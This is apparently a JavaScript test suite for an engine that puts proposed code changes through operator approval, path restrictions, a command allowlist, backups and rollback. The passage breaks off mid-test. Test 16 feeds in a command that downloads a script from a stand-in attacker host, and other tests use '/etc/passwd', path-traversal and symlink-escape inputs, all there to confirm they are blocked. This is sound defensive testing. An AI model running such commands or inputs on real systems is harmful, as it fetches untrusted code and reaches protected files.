'use strict';

const { fs, path, assert, mkTmp, rmrf, test, sysAuth } = require('./harness');
const { createTechnologyIntelligence } = require('../technology-intelligence/engine');
const { sha256Text } = require('../technology-intelligence/adoption/adoptionSchema');
const { runVerification } = require('../technology-intelligence/adoption/verificationRunner');
const { AdoptionStore } = require('../technology-intelligence/adoption/adoptionStore');
const crypto = require('node:crypto');
const { SimulationKernel } = require('../kernel/kernel');
const { computeDomainStateHash, computeStorageMetaHash, computeCommitHash } = require('../domain/worldState');

const FIXED_NOW = Date.parse('2026-12-20T00:00:00.000Z');

function mockOperatorAdapter(role = 'operator', sourceKind = 'api', authorized = true) {
  return {
    verifyOperator: (_ctx, _payload) => ({
      authorized,
      actorId: authorized ? `op-${role}` : 'denied',
      role,
      sourceKind,
      reason: authorized ? 'verified' : 'unauthorized',
    }),
  };
}

function makeEnv(dir, operatorAuthAdapter = mockOperatorAdapter()) {
  const workspaceRoot = path.join(dir, 'workspace');
  fs.mkdirSync(path.join(workspaceRoot, 'agents'), { recursive: true });
  fs.writeFileSync(path.join(workspaceRoot, 'agents', 'memory.js'), "'use strict';\nmodule.exports = { v: 1 };\n", 'utf8');

  const ti = createTechnologyIntelligence({
    storePath: path.join(dir, 'ti', 'd.json'),
    knowledgeStorePath: path.join(dir, 'ti', 'k.json'),
    sandboxStorePath: path.join(dir, 'ti', 'sandbox', 'proposals.json'),
    devAgentStorePath: path.join(dir, 'ti', 'devagent', 'integration.json'),
    adoptionStorePath: path.join(dir, 'ti', 'adoption', 'adoptions.json'),
    adoptionBackupDir: path.join(dir, 'ti', 'adoption', 'backups'),
    workspaceRoot,
    networkEnabled: false,
  }, { operatorAuthAdapter });

  return { ti, workspaceRoot };
}

function seedChangeProposal(ti, id = 'mem-1', targetSubsystem = 'agents/memory', affectedFiles = ['agents/memory.js'], skipSandboxPass = false) {
  ti.addKnowledge({
    source: 'manual',
    externalId: id,
    name: 'Bounded Memory Adapter',
    description: 'Lightweight deterministic episodic memory adapter for agents on Android/Termux.',
    url: `https://github.com/org/${id}`,
    language: 'JavaScript',
    platforms: ['linux', 'android', 'termux'],
    categories: ['autonomous_agents', 'knowledge_graphs_and_memory'],
    tags: ['agent', 'memory', 'deterministic', 'lightweight'],
    purpose: 'Episodic memory indexing',
    capabilities: ['episodic-query'],
    knownLimitations: [],
    dependencies: [],
    license: { spdxId: 'MIT' },
    timestamps: { createdAt: '2025-01-01T00:00:00.000Z', pushedAt: '2026-12-15T00:00:00.000Z' },
  }, { nowMs: FIXED_NOW });

  ti.evaluateTechnology(`manual:${id}`, { nowMs: FIXED_NOW });
  const { proposal: sbProp } = ti.createIntegrationProposal(`manual:${id}`, {
    targetSubsystem,
    affectedComponents: affectedFiles,
    nowMs: FIXED_NOW,
  });
  if (!skipSandboxPass) {
    ti.validateIntegration(sbProp.id, { nowMs: FIXED_NOW + 100 });
    ti.simulateIntegration(sbProp.id, { nowMs: FIXED_NOW + 200 });
  }
  const { tasks } = ti.createEngineeringTasks({ nowMs: FIXED_NOW + 300 });
  const task = tasks.find(t => t.knowledgeId === `manual:${id}`);
  ti.planEngineeringTask(task.taskId, { modules: affectedFiles, nowMs: FIXED_NOW + 400 });
  const { proposal: cp } = ti.createChangeProposal(task.taskId, { affectedFiles, nowMs: FIXED_NOW + 500 });
  return { cp, sbProp, task };
}

function approveFlow(ti, adoptionId, proposal) {
  const summary = ti.requestApproval(adoptionId, { nowMs: FIXED_NOW + 600 });
  return ti.approveChange(adoptionId, {
    proposalId: proposal.proposalId,
    version: 1,
    contentHash: summary.contentHash,
    note: 'approved for isolated test',
  }, { nowMs: FIXED_NOW + 700 });
}

async function run() {
  const results = [];

  results.push(await test('1. Create Adoption Plan for valid Change Proposal', async () => {
    const dir = mkTmp();
    try {
      const { ti } = makeEnv(dir);
      const { cp } = seedChangeProposal(ti, 'a1');
      const res = ti.createAdoptionPlan(cp.proposalId, {
        filePatches: [{ path: 'agents/memory.js', content: "'use strict';\nmodule.exports = { v: 2 };\n" }],
        nowMs: FIXED_NOW + 550,
      });
      assert.equal(res.action, 'created');
      assert.equal(res.adoption.status, 'policy_check');
      assert.ok(ti.getAdoptionPlan(res.adoption.adoptionId));
    } finally { rmrf(dir); }
  }));

  results.push(await test('2. Reject Adoption Plan when Change Proposal is missing', async () => {
    const dir = mkTmp();
    try {
      const { ti } = makeEnv(dir);
      assert.throws(() => ti.createAdoptionPlan('cp_missing'), e => e.code === 'not_found');
    } finally { rmrf(dir); }
  }));

  results.push(await test('3. Reject Adoption Plan when Evaluation is insufficient/rejected', async () => {
    const dir = mkTmp();
    try {
      const { ti } = makeEnv(dir);
      const { cp } = seedChangeProposal(ti, 'bad-ev');
      // Overwrite evaluation in knowledge record to insufficient_information
      const rec = ti.getKnowledge('manual:bad-ev');
      rec.analysis.latestEvaluation.recommendation = 'insufficient_information';
      ti.knowledgeStore.set(rec);

      assert.throws(
        () => ti.createAdoptionPlan(cp.proposalId, { filePatches: [{ path: 'agents/memory.js', content: 'x' }] }),
        e => e.code === 'auth.forbidden'
      );
    } finally { rmrf(dir); }
  }));

  results.push(await test('4. Reject Adoption Plan when Sandbox validation has not passed', async () => {
    const dir = mkTmp();
    try {
      const { ti } = makeEnv(dir);
      const { cp } = seedChangeProposal(ti, 'no-sb', 'agents/memory', ['agents/memory.js'], true);
      assert.throws(
        () => ti.createAdoptionPlan(cp.proposalId, { filePatches: [{ path: 'agents/memory.js', content: 'x' }] }),
        e => e.code === 'auth.forbidden'
      );
    } finally { rmrf(dir); }
  }));

  results.push(await test('5. Prohibit automatic approval & missing operatorAuthAdapter', async () => {
    const dir = mkTmp();
    try {
      const { ti } = makeEnv(dir, null); // no operatorAuthAdapter
      const { cp } = seedChangeProposal(ti, 'no-auth');
      const { adoption } = ti.createAdoptionPlan(cp.proposalId, {
        filePatches: [{ path: 'agents/memory.js', content: "'use strict';\nmodule.exports = { v: 2 };\n" }],
      });
      const summary = ti.requestApproval(adoption.adoptionId);
      assert.throws(
        () => ti.approveChange(adoption.adoptionId, { proposalId: cp.proposalId, version: 1, contentHash: summary.contentHash }),
        e => e.code === 'auth.forbidden'
      );
      assert.throws(() => ti.applyApprovedChange(adoption.adoptionId), e => e.code === 'auth.forbidden');
      assert.equal(ti.getAdoptionStatus().autoApprovalEnabled, false);
    } finally { rmrf(dir); }
  }));

  results.push(await test('6. Verify explicit operator role (DevAgent cannot approve itself)', async () => {
    const dir = mkTmp();
    try {
      const { ti } = makeEnv(dir, mockOperatorAdapter('dev', 'agent', true));
      const { cp } = seedChangeProposal(ti, 'role-chk');
      const { adoption } = ti.createAdoptionPlan(cp.proposalId, {
        filePatches: [{ path: 'agents/memory.js', content: "'use strict';\nmodule.exports = { v: 2 };\n" }],
      });
      const summary = ti.requestApproval(adoption.adoptionId);
      assert.throws(
        () => ti.approveChange(adoption.adoptionId, { proposalId: cp.proposalId, version: 1, contentHash: summary.contentHash }),
        e => e.code === 'auth.forbidden'
      );
    } finally { rmrf(dir); }
  }));

  results.push(await test('7. Bind approval strictly to specific proposalId', async () => {
    const dir = mkTmp();
    try {
      const { ti } = makeEnv(dir);
      const { cp } = seedChangeProposal(ti, 'bind-1');
      const { adoption } = ti.createAdoptionPlan(cp.proposalId, {
        filePatches: [{ path: 'agents/memory.js', content: "'use strict';\nmodule.exports = { v: 2 };\n" }],
      });
      const summary = ti.requestApproval(adoption.adoptionId);
      assert.throws(
        () => ti.approveChange(adoption.adoptionId, { proposalId: 'cp_other', version: 1, contentHash: summary.contentHash }),
        e => e.code === 'validation.invalid'
      );
    } finally { rmrf(dir); }
  }));

  results.push(await test('8. Invalidate approval if proposal contentHash changes after approval', async () => {
    const dir = mkTmp();
    try {
      const { ti } = makeEnv(dir);
      const { cp } = seedChangeProposal(ti, 'hash-inv');
      const { adoption } = ti.createAdoptionPlan(cp.proposalId, {
        filePatches: [{ path: 'agents/memory.js', content: "'use strict';\nmodule.exports = { v: 2 };\n" }],
      });
      approveFlow(ti, adoption.adoptionId, cp);

      // Tamper with contentHash after approval
      const stored = ti.getAdoptionPlan(adoption.adoptionId);
      stored.contentHash = sha256Text('tampered');
      ti.adoptionStore.set(stored);

      const status = ti.getApprovalStatus(adoption.adoptionId);
      assert.equal(status.valid, false);
      assert.equal(status.stale, true);
      assert.throws(() => ti.applyApprovedChange(adoption.adoptionId), e => e.code === 'auth.forbidden');
    } finally { rmrf(dir); }
  }));

  results.push(await test('9. Enforce allowed workspace paths', async () => {
    const dir = mkTmp();
    try {
      const { ti } = makeEnv(dir);
      const { cp } = seedChangeProposal(ti, 'abs-path');
      assert.throws(
        () => ti.createAdoptionPlan(cp.proposalId, { filePatches: [{ path: '/etc/passwd', content: 'x' }] }),
        e => e.code === 'auth.forbidden'
      );
    } finally { rmrf(dir); }
  }));

  results.push(await test('10. Block path traversal attempts', async () => {
    const dir = mkTmp();
    try {
      const { ti } = makeEnv(dir);
      const { cp } = seedChangeProposal(ti, 'trav-path');
      assert.throws(
        () => ti.createAdoptionPlan(cp.proposalId, { filePatches: [{ path: '../../outside.js', content: 'x' }] }),
        e => e.code === 'auth.forbidden'
      );
    } finally { rmrf(dir); }
  }));

  results.push(await test('11. Block symlink escape attempts', async () => {
    const dir = mkTmp();
    try {
      const { ti, workspaceRoot } = makeEnv(dir);
      const outside = path.join(dir, 'outside-secret.js');
      fs.writeFileSync(outside, 'secret', 'utf8');
      const linkPath = path.join(workspaceRoot, 'agents', 'symlink-escape.js');
      fs.symlinkSync(outside, linkPath);

      const { cp } = seedChangeProposal(ti, 'sym-1');
      assert.throws(
        () => ti.createAdoptionPlan(cp.proposalId, { filePatches: [{ path: 'agents/symlink-escape.js', content: 'x' }] }),
        e => e.code === 'auth.forbidden'
      );
    } finally { rmrf(dir); }
  }));

  results.push(await test('12. Forbid modification of protected areas (kernel, worldState, persistence, C1-C20)', async () => {
    const dir = mkTmp();
    try {
      const { ti } = makeEnv(dir);
      const { cp } = seedChangeProposal(ti, 'prot-1');
      assert.throws(
        () => ti.createAdoptionPlan(cp.proposalId, { filePatches: [{ path: 'kernel/kernel.js', content: 'x' }] }),
        e => e.code === 'auth.forbidden'
      );
    } finally { rmrf(dir); }
  }));

  results.push(await test('13. Dry-run produces diff report without modifying working files', async () => {
    const dir = mkTmp();
    try {
      const { ti, workspaceRoot } = makeEnv(dir);
      const { cp } = seedChangeProposal(ti, 'dry-1');
      const { adoption } = ti.createAdoptionPlan(cp.proposalId, {
        filePatches: [{ path: 'agents/memory.js', content: "'use strict';\nmodule.exports = { v: 2 };\n" }],
      });
      const before = fs.readFileSync(path.join(workspaceRoot, 'agents', 'memory.js'), 'utf8');
      const dry = ti.dryRunAdoption(adoption.adoptionId);
      const after = fs.readFileSync(path.join(workspaceRoot, 'agents', 'memory.js'), 'utf8');

      assert.equal(dry.dryRun, true);
      assert.equal(dry.filesCount, 1);
      assert.equal(after, before);
    } finally { rmrf(dir); }
  }));

  results.push(await test('14. Create and verify backup integrity before applying', async () => {
    const dir = mkTmp();
    try {
      const { ti } = makeEnv(dir);
      const { cp } = seedChangeProposal(ti, 'bk-1');
      const { adoption } = ti.createAdoptionPlan(cp.proposalId, {
        filePatches: [{ path: 'agents/memory.js', content: "'use strict';\nmodule.exports = { v: 2 };\n" }],
      });
      approveFlow(ti, adoption.adoptionId, cp);
      const applied = ti.applyApprovedChange(adoption.adoptionId, { nowMs: FIXED_NOW + 800 });

      assert.ok(applied.backupId);
      assert.equal(applied.backupManifest.length, 1);
      assert.ok(fs.existsSync(applied.backupManifest[0].backupFile));
    } finally { rmrf(dir); }
  }));

  results.push(await test('15. Apply approved change in isolated temp workspace & complete verification', async () => {
    const dir = mkTmp();
    try {
      const { ti, workspaceRoot } = makeEnv(dir);
      const { cp } = seedChangeProposal(ti, 'apply-1');
      const newContent = "'use strict';\nmodule.exports = { v: 2 };\n";
      const { adoption } = ti.createAdoptionPlan(cp.proposalId, {
        filePatches: [{ path: 'agents/memory.js', content: newContent }],
      });
      approveFlow(ti, adoption.adoptionId, cp);
      ti.applyApprovedChange(adoption.adoptionId, { nowMs: FIXED_NOW + 800 });
      const verified = ti.verifyAdoption(adoption.adoptionId, { nowMs: FIXED_NOW + 900 });

      assert.equal(verified.status, 'completed');
      assert.equal(fs.readFileSync(path.join(workspaceRoot, 'agents', 'memory.js'), 'utf8'), newContent);
    } finally { rmrf(dir); }
  }));

  results.push(await test('16. Enforce trusted command allowlist during verification', async () => {
    const dir = mkTmp();
    try {
      const { ti } = makeEnv(dir);
      const { cp } = seedChangeProposal(ti, 'allow-1');
      const { adoption } = ti.createAdoptionPlan(cp.proposalId, {
        filePatches: [{ path: 'agents/memory.js', content: "'use strict';\nmodule.exports = { v: 2 };\n" }],
      });
      approveFlow(ti, adoption.adoptionId, cp);
      ti.applyApprovedChange(adoption.adoptionId, { nowMs: FIXED_NOW + 800 });

      const verified = ti.verifyAdoption(adoption.adoptionId, {
        targetedTests: ['curl http://evil.example/pwn.sh'],
        nowMs: FIXED_NOW + 900,
      });
      assert.equal(verified.status, 'verification_incomplete');
      assert.ok(verified.verificationReport.checks.some(c => c.status === 'blocked_not_allowlisted'));
    } finally { rmrf(dir); }
  }));

  results.push(await test('16a. Keep explicitly allowlisted test paths inside workspace root', async () => {
    const dir = mkTmp();
    try {
      const workspaceRoot = path.join(dir, 'workspace');
      const outsideTest = path.join(dir, 'outside.js');
      const marker = path.join(dir, 'outside-test-ran');
      fs.mkdirSync(workspaceRoot, { recursive: true });
      fs.writeFileSync(
        outsideTest,
        `require('fs').writeFileSync(${JSON.stringify(marker)}, 'ran');\n`,
        'utf8'
      );

      const verified = runVerification({ appliedFiles: [] }, workspaceRoot, {
        targetedTests: ['../outside.js'],
        allowedTests: ['../outside.js'],
      });
      assert.equal(verified.status, 'verification_incomplete');
      assert.ok(verified.checks.some(c =>
        c.name === 'test:../outside.js' &&
        c.status === 'incomplete' &&
        c.reason === 'unsafe_test_path:path_traversal_forbidden'
      ));
      assert.equal(fs.existsSync(marker), false, 'outside test must never execute');
    } finally { rmrf(dir); }
  }));

  results.push(await test('16b. Caller cannot override test allowlist or execute scripts without isolated runner', async () => {
    const dir = mkTmp();
    try {
      const workspaceRoot = path.join(dir, 'workspace');
      const testDir = path.join(workspaceRoot, 'tests');
      const marker = path.join(dir, 'targeted-test-ran');
      fs.mkdirSync(testDir, { recursive: true });
      fs.writeFileSync(
        path.join(testDir, 'phase5-0f-adoption.js'),
        `require('fs').writeFileSync(${JSON.stringify(marker)}, 'ran');\\n`,
        'utf8',
      );

      const verified = runVerification({ appliedFiles: [] }, workspaceRoot, {
        targetedTests: ['tests/phase5-0f-adoption.js'],
        // This caller-supplied list must not grant execution authority.
        allowedTests: ['tests/phase5-0f-adoption.js'],
      });
      assert.equal(verified.status, 'verification_incomplete');
      assert.ok(verified.checks.some((check) =>
        check.status === 'blocked_requires_isolated_runner',
      ));
      assert.equal(fs.existsSync(marker), false, 'allowlisted test script must not execute locally');
    } finally {
      rmrf(dir);
    }
  }));

  results.push(await test('17. Detect syntax/test failure during verification', async () => {
    const dir = mkTmp();
    try {
      const { ti } = makeEnv(dir);
      const { cp } = seedChangeProposal(ti, 'fail-ver');
      const { adoption } = ti.createAdoptionPlan(cp.proposalId, {
        filePatches: [{ path: 'agents/memory.js', content: 'const broken = (;' }],
      });
      approveFlow(ti, adoption.adoptionId, cp);
      ti.applyApprovedChange(adoption.adoptionId, { nowMs: FIXED_NOW + 800 });

      const verified = ti.verifyAdoption(adoption.adoptionId, { nowMs: FIXED_NOW + 900 });
      assert.equal(verified.status, 'failed');
    } finally { rmrf(dir); }
  }));

  results.push(await test('18. Rollback restores original file and preserves backups', async () => {
    const dir = mkTmp();
    try {
      const { ti, workspaceRoot } = makeEnv(dir);
      const origContent = fs.readFileSync(path.join(workspaceRoot, 'agents', 'memory.js'), 'utf8');
      const { cp } = seedChangeProposal(ti, 'rb-1');
      const { adoption } = ti.createAdoptionPlan(cp.proposalId, {
        filePatches: [{ path: 'agents/memory.js', content: 'const broken = (;' }],
      });
      approveFlow(ti, adoption.adoptionId, cp);
      ti.applyApprovedChange(adoption.adoptionId, { nowMs: FIXED_NOW + 800 });
      ti.verifyAdoption(adoption.adoptionId, { nowMs: FIXED_NOW + 900 });

      const rolled = ti.rollbackAdoption(adoption.adoptionId, { reason: 'verification_failed', nowMs: FIXED_NOW + 1000 });
      assert.equal(rolled.status, 'rolled_back');
      assert.equal(fs.readFileSync(path.join(workspaceRoot, 'agents', 'memory.js'), 'utf8'), origContent);
      assert.ok(fs.existsSync(rolled.backupManifest[0].backupFile), 'previous backup must be preserved');
    } finally { rmrf(dir); }
  }));

  results.push(await test('19. Refuse rollback if newer user changes exist on disk', async () => {
    const dir = mkTmp();
    try {
      const { ti, workspaceRoot } = makeEnv(dir);
      const { cp } = seedChangeProposal(ti, 'rb-conflict');
      const { adoption } = ti.createAdoptionPlan(cp.proposalId, {
        filePatches: [{ path: 'agents/memory.js', content: "'use strict';\nmodule.exports = { v: 2 };\n" }],
      });
      approveFlow(ti, adoption.adoptionId, cp);
      ti.applyApprovedChange(adoption.adoptionId, { nowMs: FIXED_NOW + 800 });
      ti.verifyAdoption(adoption.adoptionId, { nowMs: FIXED_NOW + 900 });

      // Simulate newer user edit
      const userEdit = "'use strict';\nmodule.exports = { v: 99, userEdit: true };\n";
      fs.writeFileSync(path.join(workspaceRoot, 'agents', 'memory.js'), userEdit, 'utf8');

      // Transition to rollback_pending manually via rollbackAdoption -> must abort with validation.conflict
      assert.throws(
        () => ti.rollbackAdoption(adoption.adoptionId, { nowMs: FIXED_NOW + 1000 }),
        e => e.code === 'validation.invalid' || e.code === 'validation.conflict'
      );

      // Test conflict directly on failed adoption
      const { cp: cp2 } = seedChangeProposal(ti, 'rb-conf2', 'agents/memory', ['agents/other.js']);
      // Create a second adoption on a separate file
      fs.writeFileSync(path.join(workspaceRoot, 'agents', 'other.js'), 'module.exports = 1;\n', 'utf8');
      const { adoption: ad2 } = ti.createAdoptionPlan(cp2.proposalId, {
        filePatches: [{ path: 'agents/other.js', content: 'module.exports = {\n' }],
      });
      approveFlow(ti, ad2.adoptionId, cp2);
      ti.applyApprovedChange(ad2.adoptionId, { nowMs: FIXED_NOW + 800 });
      ti.verifyAdoption(ad2.adoptionId, { nowMs: FIXED_NOW + 900 });
      fs.writeFileSync(path.join(workspaceRoot, 'agents', 'other.js'), 'module.exports = 777;\n', 'utf8');

      assert.throws(
        () => ti.rollbackAdoption(ad2.adoptionId, { nowMs: FIXED_NOW + 1000 }),
        e => e.code === 'validation.conflict'
      );
      assert.equal(fs.readFileSync(path.join(workspaceRoot, 'agents', 'other.js'), 'utf8'), 'module.exports = 777;\n');
    } finally { rmrf(dir); }
  }));

  results.push(await test('20. Halt canary on first criterion failure', async () => {
    const dir = mkTmp();
    try {
      const { ti } = makeEnv(dir);
      const { cp } = seedChangeProposal(ti, 'canary-fail');
      const { adoption } = ti.createAdoptionPlan(cp.proposalId, {
        filePatches: [{ path: 'agents/memory.js', content: "'use strict';\nmodule.exports = { v: 2 };\n" }],
      });
      approveFlow(ti, adoption.adoptionId, cp);
      ti.applyApprovedChange(adoption.adoptionId, { nowMs: FIXED_NOW + 800 });
      const res = ti.verifyAdoption(adoption.adoptionId, {
        canaryCheck: () => ({ passed: false, reason: 'latency_budget_exceeded' }),
        nowMs: FIXED_NOW + 900,
      });
      assert.equal(res.status, 'failed');
      assert.equal(res.canaryReport.haltedOnFailure, true);
    } finally { rmrf(dir); }
  }));

  results.push(await test('21. Forbid re-applying already completed adoption', async () => {
    const dir = mkTmp();
    try {
      const { ti } = makeEnv(dir);
      const { cp } = seedChangeProposal(ti, 'reapply');
      const { adoption } = ti.createAdoptionPlan(cp.proposalId, {
        filePatches: [{ path: 'agents/memory.js', content: "'use strict';\nmodule.exports = { v: 2 };\n" }],
      });
      approveFlow(ti, adoption.adoptionId, cp);
      ti.applyApprovedChange(adoption.adoptionId, { nowMs: FIXED_NOW + 800 });
      ti.verifyAdoption(adoption.adoptionId, { nowMs: FIXED_NOW + 900 });

      assert.throws(() => ti.applyApprovedChange(adoption.adoptionId), e => e.code === 'validation.invalid');
    } finally { rmrf(dir); }
  }));

  results.push(await test('22. Preserve immutable approval audit log & reload from disk', async () => {
    const dir = mkTmp();
    try {
      const { ti } = makeEnv(dir);
      const { cp } = seedChangeProposal(ti, 'audit-1');
      const { adoption } = ti.createAdoptionPlan(cp.proposalId, {
        filePatches: [{ path: 'agents/memory.js', content: "'use strict';\nmodule.exports = { v: 2 };\n" }],
      });
      approveFlow(ti, adoption.adoptionId, cp);

      const audit = ti.adoptionStore.getAuditLog();
      assert.equal(audit.length, 1);
      assert.equal(audit[0].action, 'approved');
      assert.equal(audit[0].actorId, 'op-operator');
      assert.equal(ti.listAdoptions().length, 1);
      assert.ok(ti.getAdoptionReport(adoption.adoptionId));
    } finally { rmrf(dir); }
  }));

  results.push(await test('23. Zero mutation of SimulationKernel & WorldState', async () => {
    const dir = mkTmp();
    try {
      const kernelDir = path.join(dir, 'kernel');
      const fastFs = { ...fs, fsyncSync: () => {} };
      const k = new SimulationKernel({ dataDir: kernelDir, fsAdapter: fastFs }).init({
        seed: 'phase5f-iso',
        worldId: 'w-5f',
      });
      k.tick(sysAuth());
      const hashBefore = computeCommitHash(
        computeDomainStateHash(k.getState()),
        computeStorageMetaHash(k.getStorageMeta())
      );

      const { ti } = makeEnv(dir);
      const { cp } = seedChangeProposal(ti, 'ws-5f');
      const { adoption } = ti.createAdoptionPlan(cp.proposalId, {
        filePatches: [{ path: 'agents/memory.js', content: "'use strict';\nmodule.exports = { v: 2 };\n" }],
      });
      approveFlow(ti, adoption.adoptionId, cp);
      ti.applyApprovedChange(adoption.adoptionId, { nowMs: FIXED_NOW + 800 });
      ti.verifyAdoption(adoption.adoptionId, { nowMs: FIXED_NOW + 900 });

      const hashAfter = computeCommitHash(
        computeDomainStateHash(k.getState()),
        computeStorageMetaHash(k.getStorageMeta())
      );
      assert.equal(hashAfter, hashBefore);
      k.close();
    } finally { rmrf(dir); }
  }));

  results.push(await test('24. Preserve contracts of previous stages 5.0-A through 5.0-E', async () => {
    const dir = mkTmp();
    try {
      const { ti } = makeEnv(dir);
      const expectedMethods = [
        'searchTechnologies', 'discoverByCategory', 'getDiscoveryResults', 'getDiscoveryStatus',
        'ingestDiscoveryResults', 'addKnowledge', 'updateKnowledge', 'getKnowledge',
        'searchKnowledge', 'getKnowledgeByCategory', 'getKnowledgeHistory', 'getKnowledgeStatus',
        'evaluateTechnology', 'evaluateAll', 'getEvaluation', 'compareTechnologies', 'getEvaluationStatus',
        'createIntegrationProposal', 'getIntegrationProposal', 'listIntegrationProposals',
        'planIntegration', 'validateIntegration', 'simulateIntegration', 'getIntegrationReport', 'getSandboxStatus',
        'analyzeTechnologyOpportunities', 'createEngineeringTasks', 'getEngineeringTasks', 'getEngineeringTask',
        'planEngineeringTask', 'createChangeProposal', 'getChangeProposal', 'listChangeProposals', 'getDevAgentIntegrationStatus',
        'createAdoptionPlan', 'getAdoptionPlan', 'requestApproval', 'approveChange', 'rejectChange',
        'getApprovalStatus', 'dryRunAdoption', 'applyApprovedChange', 'verifyAdoption', 'rollbackAdoption',
        'getAdoptionReport', 'listAdoptions', 'getAdoptionStatus',
      ];
      for (const m of expectedMethods) {
        assert.equal(typeof ti[m], 'function', `missing contract method: ${m}`);
      }
    } finally { rmrf(dir); }
  }));

  results.push(await test('25. Adoption and approval audit store verifies integrity and rolls back failed writes', async () => {
    const dir = mkTmp();
    try {
      const { ti } = makeEnv(dir);
      const { cp } = seedChangeProposal(ti, 'adoption-store-integrity', 'agents/memory', ['agents/memory.js']);
      const planned = ti.createAdoptionPlan(cp.proposalId, {
        filePatches: [{ path: 'agents/memory.js', content: "'use strict';\\nmodule.exports = { v: 2 };\\n" }],
        nowMs: FIXED_NOW + 550,
      });
      approveFlow(ti, planned.adoption.adoptionId, cp);

      const storePath = ti.adoptionStore.storePath;
      const originalBytes = fs.readFileSync(storePath, 'utf8');
      const saved = JSON.parse(originalBytes);
      assert.equal(saved.version, 2);
      assert.equal(
        saved.integrityDigest,
        crypto.createHash('sha256')
          .update(JSON.stringify({ adoptions: saved.adoptions, approvalAudit: saved.approvalAudit }))
          .digest('hex'),
      );

      const reopened = new AdoptionStore(storePath);
      assert.equal(reopened.get(planned.adoption.adoptionId).adoptionId, planned.adoption.adoptionId);
      assert.equal(reopened.getAuditLog().length, saved.approvalAudit.length);
      assert.equal(reopened.stats().integrityStatus, 'verified');

      const legacyDir = path.join(dir, 'adoption-store-test');
      fs.mkdirSync(legacyDir, { recursive: true });
      const legacyPath = path.join(legacyDir, 'legacy-v1.json');
      fs.writeFileSync(legacyPath, JSON.stringify({
        version: 1,
        adoptions: saved.adoptions,
        approvalAudit: saved.approvalAudit,
      }));
      const legacy = new AdoptionStore(legacyPath);
      assert.equal(legacy.get(planned.adoption.adoptionId).adoptionId, planned.adoption.adoptionId);
      assert.equal(legacy.stats().integrityStatus, 'verified_legacy');

      const tamperedPath = path.join(legacyDir, 'tampered-v2.json');
      const tampered = JSON.parse(originalBytes);
      tampered.approvalAudit[0].action = 'tampered_without_digest_update';
      fs.writeFileSync(tamperedPath, JSON.stringify(tampered));
      const rejected = new AdoptionStore(tamperedPath);
      assert.equal(rejected.get(planned.adoption.adoptionId), null);
      assert.equal(rejected.stats().corruptedSkipped, 1);
      assert.equal(rejected.stats().integrityStatus, 'corrupt');

      const faultFs = {
        ...fs,
        renameSync() {
          const error = new Error('injected adoption rename failure');
          error.code = 'EIO';
          throw error;
        },
      };
      const faulted = new AdoptionStore(storePath, 200, { fs: faultFs });
      const original = faulted.get(planned.adoption.adoptionId);
      const originalAuditCount = faulted.getAuditLog().length;
      faulted.set({ ...original, updatedAt: new Date(FIXED_NOW + 900).toISOString() });
      faulted.appendAudit({
        at: new Date(FIXED_NOW + 900).toISOString(),
        action: 'fault-injected',
        adoptionId: planned.adoption.adoptionId,
      });
      assert.throws(() => faulted.save(), (error) => error.code === 'EIO');
      assert.equal(fs.readFileSync(storePath, 'utf8'), originalBytes);
      assert.equal(faulted.get(planned.adoption.adoptionId).updatedAt, original.updatedAt);
      assert.equal(faulted.getAuditLog().length, originalAuditCount);
    } finally {
      rmrf(dir);
    }
  }));

  results.push(await test('26. Refuse operator approval after the source Evaluation becomes stale', async () => {
    const dir = mkTmp();
    try {
      const { ti } = makeEnv(dir);
      const { cp } = seedChangeProposal(ti, 'stale-before-approval', 'agents/memory', ['agents/memory.js']);
      const planned = ti.createAdoptionPlan(cp.proposalId, {
        filePatches: [{ path: 'agents/memory.js', content: "'use strict';\\nmodule.exports = { v: 2 };\\n" }],
        nowMs: FIXED_NOW + 550,
      });
      const summary = ti.requestApproval(planned.adoption.adoptionId, { nowMs: FIXED_NOW + 600 });
      const knowledgeId = cp.sourceReferences.knowledgeId;
      ti.updateKnowledge(knowledgeId, {
        description: 'Knowledge changed after adoption plan creation.',
      }, { nowMs: FIXED_NOW + 700 });
      ti.evaluateTechnology(knowledgeId, { nowMs: FIXED_NOW + 800 });

      assert.throws(() => ti.approveChange(planned.adoption.adoptionId, {
        proposalId: cp.proposalId,
        version: 1,
        contentHash: summary.contentHash,
        note: 'stale approval attempt',
      }, { nowMs: FIXED_NOW + 900 }), (error) => error.code === 'auth.forbidden');
      assert.equal(ti.getAdoptionPlan(planned.adoption.adoptionId).status, 'awaiting_approval');
    } finally {
      rmrf(dir);
    }
  }));

  results.push(await test('27. Refuse applying an approved change after Evaluation evidence changes', async () => {
    const dir = mkTmp();
    try {
      const { ti, workspaceRoot } = makeEnv(dir);
      const { cp } = seedChangeProposal(ti, 'stale-before-apply', 'agents/memory', ['agents/memory.js']);
      const planned = ti.createAdoptionPlan(cp.proposalId, {
        filePatches: [{ path: 'agents/memory.js', content: "'use strict';\\nmodule.exports = { v: 2 };\\n" }],
        nowMs: FIXED_NOW + 550,
      });
      approveFlow(ti, planned.adoption.adoptionId, cp);
      const target = path.join(workspaceRoot, 'agents', 'memory.js');
      const before = fs.readFileSync(target, 'utf8');

      const knowledgeId = cp.sourceReferences.knowledgeId;
      ti.updateKnowledge(knowledgeId, {
        description: 'Knowledge changed after operator approval.',
      }, { nowMs: FIXED_NOW + 1000 });
      ti.evaluateTechnology(knowledgeId, { nowMs: FIXED_NOW + 1100 });

      assert.throws(() => ti.applyApprovedChange(planned.adoption.adoptionId, {
        nowMs: FIXED_NOW + 1200,
      }), (error) => error.code === 'auth.forbidden');
      assert.equal(fs.readFileSync(target, 'utf8'), before);
    } finally {
      rmrf(dir);
    }
  }));

  results.push(await test('28. Reject adoption file scope that exceeds the Change Proposal declaration', async () => {
    const dir = mkTmp();
    try {
      const { ti } = makeEnv(dir);
      const { cp } = seedChangeProposal(ti, 'undeclared-target', 'agents/memory', ['agents/memory.js']);
      assert.throws(() => ti.createAdoptionPlan(cp.proposalId, {
        filePatches: [{ path: 'agents/other.js', content: "'use strict';\\nmodule.exports = {};\\n" }],
        nowMs: FIXED_NOW + 550,
      }), (error) => error.code === 'auth.forbidden' &&
        error.details.policy.violations.some((item) => item.code === 'undeclared_target_path'));
    } finally {
      rmrf(dir);
    }
  }));

  results.push(await test('29. Caller cannot replace operator authority or redirect the approved workspace', async () => {
    const dir = mkTmp();
    try {
      const { ti, workspaceRoot } = makeEnv(dir, null);
      const { cp } = seedChangeProposal(ti, 'trusted-authority', 'agents/memory', ['agents/memory.js']);
      const attackerRoot = path.join(dir, 'attacker-workspace');
      fs.mkdirSync(attackerRoot, { recursive: true });
      const planned = ti.createAdoptionPlan(cp.proposalId, {
        workspaceRoot: attackerRoot,
